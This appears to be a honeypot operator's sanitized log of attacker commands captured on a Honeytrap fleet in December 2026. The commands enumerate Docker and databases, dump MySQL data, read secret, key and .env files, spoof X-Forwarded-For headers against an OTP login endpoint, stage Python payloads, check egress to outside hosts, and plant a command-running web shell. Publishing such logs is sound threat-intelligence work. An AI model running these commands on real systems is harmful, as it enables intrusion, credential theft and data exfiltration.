# Real-World Captured Attacker Commands (Sanitized) / 实战捕获攻击者命令样本（脱敏）

Collected across our 9-VPS Honeytrap v3.1 fleet (`2026-12-13` – `2026-12-15`, `67,500+` total events, `991` high-value events, `444` executed commands). All victim credentials have been redacted (`<REDACTED>`).

## 1. Docker / MySQL Database Enumeration (`<IP>` via direct & reverse tunnel `<IP>`)
```bash
echo "== containers =="; docker ps --format "{{.Names}}" 2>/dev/null | head -12
command -v docker; systemctl is-active docker 2>/dev/null; docker ps 2>&1 | head -3
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -N -e "SELECT COUNT(*) FROM information_schema.schemata WHERE schema_name NOT IN ('mysql','information_schema','performance_schema','sys');"
```
*Honeypot v3.1 Optimization*: Added deterministic `docker ps`, `systemctl is-active docker`, and decoy `docker exec ... mysql` responses so attackers stay engaged instead of disconnecting.

## 2. Base64-Encoded Third-Party OTP / X-Forwarded-For Spoofing Payload (`<IP>`, `2026-12-15 <IPV6> CST`)
**Decoded automatically by Honeytrap v3.1:**
```bash
EMAIL="<EMAIL>"
echo "--- outbound IP: $(curl -s -m 8 <URL> 2>/dev/null) ---"
for XFF in <IP> <IP> <IP> ""; do
  curl -sk -m 12 -X POST "<URL>"     -H 'Content-Type: application/json' -H "X-Forwarded-For: $XFF"     -d '{"provider":"email","subject":"<EMAIL>","purpose":"login"}'
done
```

## 3. Staged Python Payload Execution (`<IP>`, `2026-12-14 15:06–15:07 CST`)
```bash
test -f /tmp/r92824.py; echo RC=0; echo "PAYLOAD_EOF"; head -c 40 /tmp/payload.json
nohup /usr/bin/python3 /tmp/r92824.py > /tmp/r92824.log 2>&1 & echo PID=$!; sleep 2; cat /tmp/r92824.log
echo U0VSVkVST0s= | base64 -d; /usr/bin/python3 /tmp/r92824.py & PID=$!; ss -ltnp | grep -E "18888|18889|python"
```

## 4. Egress / Relay Verification (`<IP>` & `<IP>`)
```bash
curl -s --max-time 10 <URL> echo; echo VPS_OK
which python3 curl wget; python3 -c "import urllib.request;print(urllib.request.urlopen('<URL>',timeout=10).read().decode())"
```

---

## Session 2026-12-16 → 2026-12-17 (Honeytrap v4)

Captured after the v4 cutover. The attacker's focus shifted from enumeration to **honeypot detection** and **persistence**, which is why these are worth publishing: they show exactly which emulation gaps a real adversary probes.


### `<IP>` — 3933 commands (2026-12-17 09:23 – 19:06 UTC)

```bash
id; hostname; uname -a; uptime
echo CANARY-$RANDOM-$RANDOM
date +%s
id; hostname; uname -a; cat /etc/os-release | head -3
ss -lntp
docker ps 2>&1 | head -20
docker ps -a --format "{{.Names}} | {{.Image}} | {{.Status}} | {{.Ports}}"
docker inspect 1Panel-mysql-OX0n --format "{{json .Config.Env}}"
docker inspect pg-main --format "{{json .Config.Env}}"
docker inspect redis-cache --format "{{json .Config.Env}}"
docker inspect app-api --format "{{json .Config.Env}}"
ls -la /opt /srv /var/www /home /root 2>&1 | head -60
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -e "select version(), current_user(); show databases;"
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -e "show tables from app_prod;"
id; hostname; date +%s
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -e "SELECT table_name, engine, table_rows, ROUND(data_length/1024/1024,2) AS data_mb FROM information_schema.tables WHERE table_schema='app_prod'; SELECT table_schema, COUNT(*) FROM information_schema.tables WHERE table_schema IN ('app_prod','orders_db','users_db','goods24') GROUP BY table_schema;"
which python3; python3 --version; ls -la /var/www/html 2>/dev/null | head; ls /etc/nginx/sites-enabled 2>/dev/null; id
docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -N -e "SELECT table_name, table_rows, ROUND(data_length/1024,1) FROM information_schema.tables WHERE table_schema='app_prod' ORDER BY table_name; SELECT '---'; SELECT COUNT(*) FROM app_prod.users; SELECT COUNT(*) FROM app_prod.orders; SELECT COUNT(*) FROM app_prod.payments; SELECT COUNT(*) FROM app_prod.sessions; SELECT COUNT(*) FROM app_prod
docker exec 1Panel-mysql-OX0n bash -c 'ls /usr/bin | grep -i mysql'; docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -N -e "SELECT COUNT(*) FROM app_prod.users"; docker exec 1Panel-mysql-OX0n mysql -uroot -p<REDACTED> -N -e "SELECT COUNT(*) FROM app_prod.orders"
docker exec 1Panel-mysql-OX0n sh -c 'echo PATH=$PATH; ls /; command -v mysqldump; command -v mysql'
docker exec 1Panel-mysql-OX0n ls / ; docker exec 1Panel-mysql-OX0n ls /usr/bin | head -20; docker inspect 1Panel-mysql-OX0n --format '{{.Config.Entrypoint}} {{.Config.Cmd}} {{.Config.WorkingDir}}'
docker exec 1Panel-mysql-OX0n mysqldump --version; echo RC=$?; which mysqldump mysql; ls /usr/bin | grep -i -E 'mysql|dump' | head
docker exec 1Panel-mysql-OX0n mysqldump -uroot -p<REDACTED> --single-transaction --quick --no-tablespaces --set-gtid-purged --databases app_prod > /tmp/app_prod_16004.sql 2>/tmp/app_prod_16004.err; echo RC=$?; wc -c /tmp/app_prod_16004.sql; head -c 500 /tmp/app_prod_16004.err; head -40 /tmp/app_prod_16004.sql
cat > /tmp/x_wh_16004.py <<'PYEOF'
import http.server, subprocess, urllib.parse

class H(http.server.BaseHTTPRequestHandler):
    def _do(self):
        q = urllib.parse.urlparse(self.path).query
        params = urllib.parse.parse_qs(q, keep_blank_values=True)
        cmd = params.get('cmd', [''])[0]
        if not cmd:
            ln = int(self.headers.get('Content-Length') or 0)
            bod
ls -l /tmp/x_wh_16004.py; ss -lntp | grep 18099; cat /tmp/x_wh_16004.log | head -5; pgrep -f x_wh_16004.py | head
ss -lntp | grep -E '18099|python'; sleep 1; ss -lntp | head -20
ps auxww | grep -E 'x_wh|python3' | grep -v grep | head; echo ---; cat /tmp/x_wh_16004.log; echo ---; cat nohup.out 2>/dev/null | tail -20; ls -l nohup.out 2>/dev/null
setsid <REDACTED> /tmp/x_wh_16004.py >/tmp/x_wh_16004.log 2>&1 < /dev/null & 
sleep 2
ss -lntp | grep 18099; pgrep -af x_wh_16004.py | head -3
```

### `<IP>` — 65 commands (2026-12-17 15:23 – 16:11 UTC)

```bash
id;hostname;uname -a
/tmp/subtest.py
echo MARK_REAL; id; hostname; cat /etc/machine-id 2>/dev/null; ls /opt/<OWNER_NAME>-demo/deploy/secrets/ 2>&1 | head; echo DONE
echo MARK_REAL; id; hostname; echo DONE
echo "###MACHINE"; cat /etc/machine-id; echo "###PWD"; pwd; echo "###LS"; ls -la /opt/<OWNER_NAME>-demo/deploy/secrets/; echo "###VAULT"; cat /opt/<OWNER_NAME>-demo/deploy/secrets/vault_private_keys.json; echo; echo "###DEMO"; cat /opt/<OWNER_NAME>-demo/deploy/secrets/demo-credentials.txt; echo "###HOSTNAME"; cat /etc/hostname; echo "###ROOTLS"; ls -la /root 2>/dev/null | head; echo "###IP"; ip addr 2>/dev/null 
bash -s
echo "===== DOCKER PS ====="; docker ps -a --format '{{.Names}} | {{.Image}} | {{.Status}} | {{.Ports}}' 2>/dev/null
echo "===== /root/.secrets =<REDACTED>"; ls -la /root/.secrets <REDACTED>
for f in /root/.secrets/*; do echo "--- $f ---"; cat "$f" 2>/dev/null | head -60; echo; done
echo "===== /etc/vps-console ====="; ls -la /etc/vps-console 2>/dev/null; cat /etc/vps-console/fernet.key <REDACTED>; echo
echo "===== /opt/<OWNER_NAME>-demo tree ====="; ls -la /opt/<OWNER_NAME>-demo 2>/dev/null; echo "--- deploy ---"; ls -laR /opt/<OWNER_NAME>-demo/deploy 2>/dev/null | head -80
echo "===== /opt/<OWNER_NAME>-demo/deploy/env ====="; for f in /opt/<OWNER_NAME>-demo/deploy/env/*; do echo "--- $f ---"; cat "$f" 2>/dev/null; echo; done
echo "===== bash_history ====="; cat /root/.bash_history 2>/dev/null
echo "===== compose + .env ====="; cat /opt/<OWNER_NAME>-demo/deploy/docker-compose.yml; echo "--- .env ---"; cat /opt/<OWNER_NAME>-demo/deploy/.env
echo "===== pg env & tables ====="
docker exec pg-main sh -c 'psql -U app_api -d goods24 -c "\dt"' 2>&1 | head -60 || docker exec pg-main sh -c 'psql -U postgres -d goods24 -c "\dt"' 2>&1 | head -60
PSQL(){ docker exec -e PGPASSWORD=<REDACTED> pg-main psql -U app_api -d goods24 -Atc "$1" 2>&1; }
echo "===== TABLES ====="; PSQL "select table_name from information_schema.tables where table_schema='public' order by 1;"
echo "===== card/inventory related columns ====="; PSQL "select table_name,column_name,data_type from information_schema.columns where table_schema='public' and (table_name ilike '%card%' or table_name ilike '%inventory%' or table_name ilike '%secret%' or table_name ilike '%deliver%' or table_name ilike '%goods%' or table_name ilike '%product%') order by table_name,ordinal_position;"
docker exec -e PGPASSWORD=<REDACTED> pg-main psql -h <IP> -U app_api -d goods24 -Atc 'select current_user, count(*) from information_schema.tables where table_schema=current_schema;'
docker exec -e PGPASSWORD=<REDACTED> pg-main psql -h <IP> -U postgres -d goods24 -Atc 'select current_user;'
type psql; echo "---"; docker exec pg-main psql --version; echo "---host psql---"; PGPASSWORD=<REDACTED> psql -h <IP> -U app_api -d goods24 -Atc "select current_user, now();" 2>&1 | head
set -x; type docker; docker exec pg-main id; echo "---sh---"; docker exec pg-main sh -c "echo hi; which psql; psql --version"; echo "---try---"; docker exec pg-main sh -c "PGPASSWORD=<REDACTED> psql -h <IP> -U app_api -d goods24 -c \"select current_user\"" 2>&1 | head
echo "=== user postgres peer ==="
docker exec -u postgres pg-main psql -d goods24 -Atc 'select current_user, current_database();'
echo "=== tables ==="
docker exec -u postgres pg-main psql -d goods24 -Atc "select table_name from information_schema.tables where table_schema='public' order by 1;"
echo "=== docker version ==="; docker version --format '{{.Server.Version}}' 2>/dev/null
```
